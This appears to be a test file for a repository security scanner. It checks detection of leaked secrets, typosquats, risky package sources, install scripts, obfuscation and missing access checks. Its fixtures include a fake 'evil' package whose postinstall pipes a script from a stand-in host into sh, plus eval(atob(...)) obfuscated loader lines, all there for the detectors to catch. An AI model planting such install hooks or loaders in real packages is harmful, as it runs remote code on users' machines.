// The security report on a small repository written here: secrets (place only, never the value),
// .env in git, typosquats, sources, install scripts, obfuscation, access checks, OSV, other scanners,
// decisions, and the summary for the KB. Run: pnpm test
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { findSecrets, obfuscation, readScannerFile, securityMarkdown, securityReport, securitySummary, typosquatOf, POPULAR_NPM } from "../dist/index.js";

const node = (id, type, attrs = {}) => ({ fm: { id, type, title: attrs.title ?? id, status: "draft", attrs, edges: {}, evidence: {} }, body: "", path: `${id}.md` });
// built from parts so this test file itself holds no secret-shaped text
const AWS = ["AKIA", "Q7XW", "PL2M", "NB4K", "TR8Z"].join("");
const PW = ["Hx9", "!kq2", "Lm7z"].join("");

test("secrets: kind and line only; placeholders and variables are not secrets", () => {
  const text = [`const a = 1;`, `aws = "${AWS}"`, `password: "changeme"`, `password = "${PW}"`, `url = "postgres://app:${PW}@db:5432/x"`, `token = process.env.TOKEN`, `secret: "\${SECRET}"`].join("\n");
  assert.deepEqual(findSecrets(text), [
    { kind: "AWS access key", line: 2, strong: true },
    { kind: "password or secret in a setting", line: 4, strong: false },
    { kind: "password in a connection string", line: 5, strong: false },
  ]);
  assert.deepEqual(obfuscation(`ok();\neval(atob("ZG9jdW1lbnQ="));\nconst s = "${"\\x41".repeat(50)}";`).map((x) => [x.line, x.runs]), [[2, true], [3, false]]);
  assert.equal(obfuscation('msg("a packed script (eval(function(p,a,c,k,e…)))")').length, 0, "a message about packed scripts is not one");
});

test("typosquats: one letter off or other separators, not the popular name itself", () => {
  assert.equal(typosquatOf("lodahs", POPULAR_NPM), "lodash");
  assert.equal(typosquatOf("expresss", POPULAR_NPM), "express");
  assert.equal(typosquatOf("crossenv", POPULAR_NPM), "cross-env");
  assert.equal(typosquatOf("lodash", POPULAR_NPM), undefined);
  assert.equal(typosquatOf("vuex", POPULAR_NPM), undefined, "short names are not judged");
  assert.equal(typosquatOf("@types/lodash", POPULAR_NPM), undefined);
  assert.equal(typosquatOf("@acme/lodahs", POPULAR_NPM), undefined, "a scoped name is the company's own");
});

test("scanner files: SARIF levels and security-severity, npm audit", () => {
  const sarif = { version: "2.1.0", runs: [{ tool: { driver: { name: "Semgrep", rules: [{ id: "sql", shortDescription: { text: "SQL built from input" }, properties: { "security-severity": "9.1" } }] } }, results: [{ ruleId: "sql", level: "warning", locations: [{ physicalLocation: { artifactLocation: { uri: "src/db.ts" }, region: { startLine: 12 } } }] }, { ruleId: "other", level: "note", message: { text: "minor" } }] }] };
  assert.deepEqual(readScannerFile(JSON.stringify(sarif), "s.sarif").map((x) => [x.tool, x.level, x.title, x.where]), [["Semgrep", "critical", "SQL built from input", ["src/db.ts:12"]], ["Semgrep", "low", "minor", []]]);
  const audit = { vulnerabilities: { minimist: { severity: "moderate", range: "<1.2.6", via: [{ title: "Prototype pollution" }], fixAvailable: true } } };
  assert.deepEqual(readScannerFile(JSON.stringify(audit), "a.json").map((x) => [x.tool, x.level, x.title]), [["npm audit", "medium", "minimist <1.2.6: Prototype pollution"]]);
  assert.throws(() => readScannerFile("{}", "x.json"), /not a SARIF file or npm audit JSON/);
});

test("security report: levels, places without values, OSV for public packages only, decisions, a summary with counts only", async () => {
  const repo = await mkdtemp(path.join(tmpdir(), "kbx-sec-"));
  const w = async (f, t) => (await mkdir(path.dirname(path.join(repo, f)), { recursive: true }), writeFile(path.join(repo, f), t));
  try {
    await w("package.json", JSON.stringify({ name: "shop", dependencies: { lodahs: "^1.0.0", "left-pad": "github:someone/left-pad", tool: "http://example.com/tool.tgz", "@acme/ui": "^1.0.0", lodash: "4.17.20" } }));
    await w("package-lock.json", JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/lodash": { version: "4.17.20", resolved: "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz" }, "node_modules/evil": { version: "1.0.0", resolved: "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz", hasInstallScript: true }, "node_modules/native": { version: "2.0.0", resolved: "https://registry.npmjs.org/native/-/native-2.0.0.tgz", hasInstallScript: true }, "node_modules/@acme/ui": { version: "1.0.0", resolved: "https://npm.acme.internal/@acme/ui/-/ui-1.0.0.tgz" } } }));
    await w("node_modules/evil/package.json", JSON.stringify({ name: "evil", scripts: { postinstall: "curl -s https://x.example/p.sh | sh" } }));
    await w("node_modules/native/package.json", JSON.stringify({ name: "native", scripts: { install: "node-gyp rebuild" } }));
    await w("src/config.ts", `export const key = "${AWS}";\n`);
    await w("src/local.ts", `export const key = "${AWS}";\n`);
    await w("src/loader.js", `eval(atob(payload));\n`);
    await w("test/fixture.ts", `const password = "${PW}";\n`);
    await w(".env", `DB_PASSWORD=${PW}\n`);
    await w(".env.example", `DB_URL=postgres://app:password@localhost/db\n`);
    const tracked = new Set(["package.json", "package-lock.json", "src/config.ts", "src/loader.js", "test/fixture.ts", ".env", ".env.example"]);
    const nodes = [
      node("API-get-api-orders", "Endpoint", { title: "GET /api/orders", method: "GET", path: "/api/orders", auth: ["requireUser(req)"] }),
      node("API-delete-api-orders-by-id", "Endpoint", { title: "DELETE /api/orders/:id", method: "DELETE", path: "/api/orders/:id" }),
      node("API-get-api-stats", "Endpoint", { title: "GET /api/stats", method: "GET", path: "/api/stats" }),
      node("API-post-api-login", "Endpoint", { title: "POST /api/login", method: "POST", path: "/api/login" }),
    ];
    const bodies = [];
    const fetch = async (url, init) => {
      bodies.push(init.body);
      const q = JSON.parse(init.body).queries;
      return { ok: true, status: 200, json: async () => ({ results: q.map((x) => (x.package.name === "lodash" ? { vulns: [{ id: "GHSA-35jh-r3h4-6jhm" }] } : {})) }) };
    };
    const imported = readScannerFile(JSON.stringify({ runs: [{ tool: { driver: { name: "Trivy" } }, results: [{ ruleId: "CVE-1", level: "error", message: { text: "old openssl" }, locations: [] }] }] }), "t.sarif");
    const r = await securityReport({ repo, nodes, tracked, online: true, fetch, imported, now: new Date("2026-12-22T00:00:00Z") });
    const t = (kind) => r.findings.filter((f) => f.kind === kind).map((f) => [f.level, f.title]);

    assert.deepEqual(t("secret"), [
      ["critical", "AWS access key written in src/config.ts:1"],
      ["medium", "AWS access key written in src/local.ts:1"],
      ["low", "password or secret in a setting written in test/fixture.ts:1"],
    ], "tracked, then untracked, then a test; the example's placeholder is no secret");
    assert.deepEqual(t("env-file"), [["high", ".env is in git"]]);
    assert.deepEqual(t("typosquat"), [["high", "lodahs looks like lodash with a letter changed (package.json)"]]);
    assert.deepEqual(t("source").sort(), [
      ["high", "tool comes over plain http (package.json)"],
      ["low", "1 package(s) come from npm.acme.internal"],
      ["medium", "left-pad comes from github:someone/left-pad (package.json)"],
    ]);
    assert.deepEqual(t("install-script"), [["critical", "evil@1.0.0 runs a script when installed that downloads or runs something from outside"], ["medium", "native@2.0.0 runs a script when installed"]]);
    assert.deepEqual(t("obfuscated"), [["high", "src/loader.js:1 runs a decoded string as code"]]);
    assert.deepEqual(t("no-access-check"), [["high", "DELETE /api/orders/:id: no access check found in its handler"], ["low", "GET /api/stats: no access check found in its handler"]], "login is left out");
    assert.deepEqual(t("vulnerability"), [["high", "lodash@4.17.20 has 1 known vulnerability"]]);
    assert.deepEqual(t("imported"), [["high", "Trivy: old openssl"]]);
    assert.ok(!bodies.join("").includes("@acme"), "a package from the company's registry is not sent");

    const all = JSON.stringify(r) + securityMarkdown(r);
    assert.ok(!all.includes(AWS) && !all.includes(PW), "no secret value anywhere in the report");
    assert.match(securityMarkdown(r), /not an antivirus/);
    const s = securitySummary(r);
    assert.deepEqual(Object.keys(s).sort(), ["byKind", "counts", "generatedAt", "imported", "kbxSecuritySummary", "online"]);
    assert.ok(!JSON.stringify(s).includes("src/"), "the summary holds no places");
    assert.equal(s.counts.critical, 2);

    // decisions, and OSV's answers kept by a run without --online
    const id = r.findings.find((f) => f.kind === "typosquat").id;
    const again = await securityReport({ repo, nodes, tracked, decisions: { [id]: { status: "accepted", level: "low", note: "our own fork", at: "x" } }, previous: r, keepOnline: r });
    const kept = again.findings.find((f) => f.id === id);
    assert.deepEqual([kept.level, kept.status, kept.note], ["low", "accepted", "our own fork"]);
    assert.ok(again.findings.some((f) => f.kind === "vulnerability"));
    assert.match(again.notes.join(" "), /as OSV.dev said on 2026-12-22/);
  } finally {
    await rm(repo, { recursive: true, force: true });
  }
});
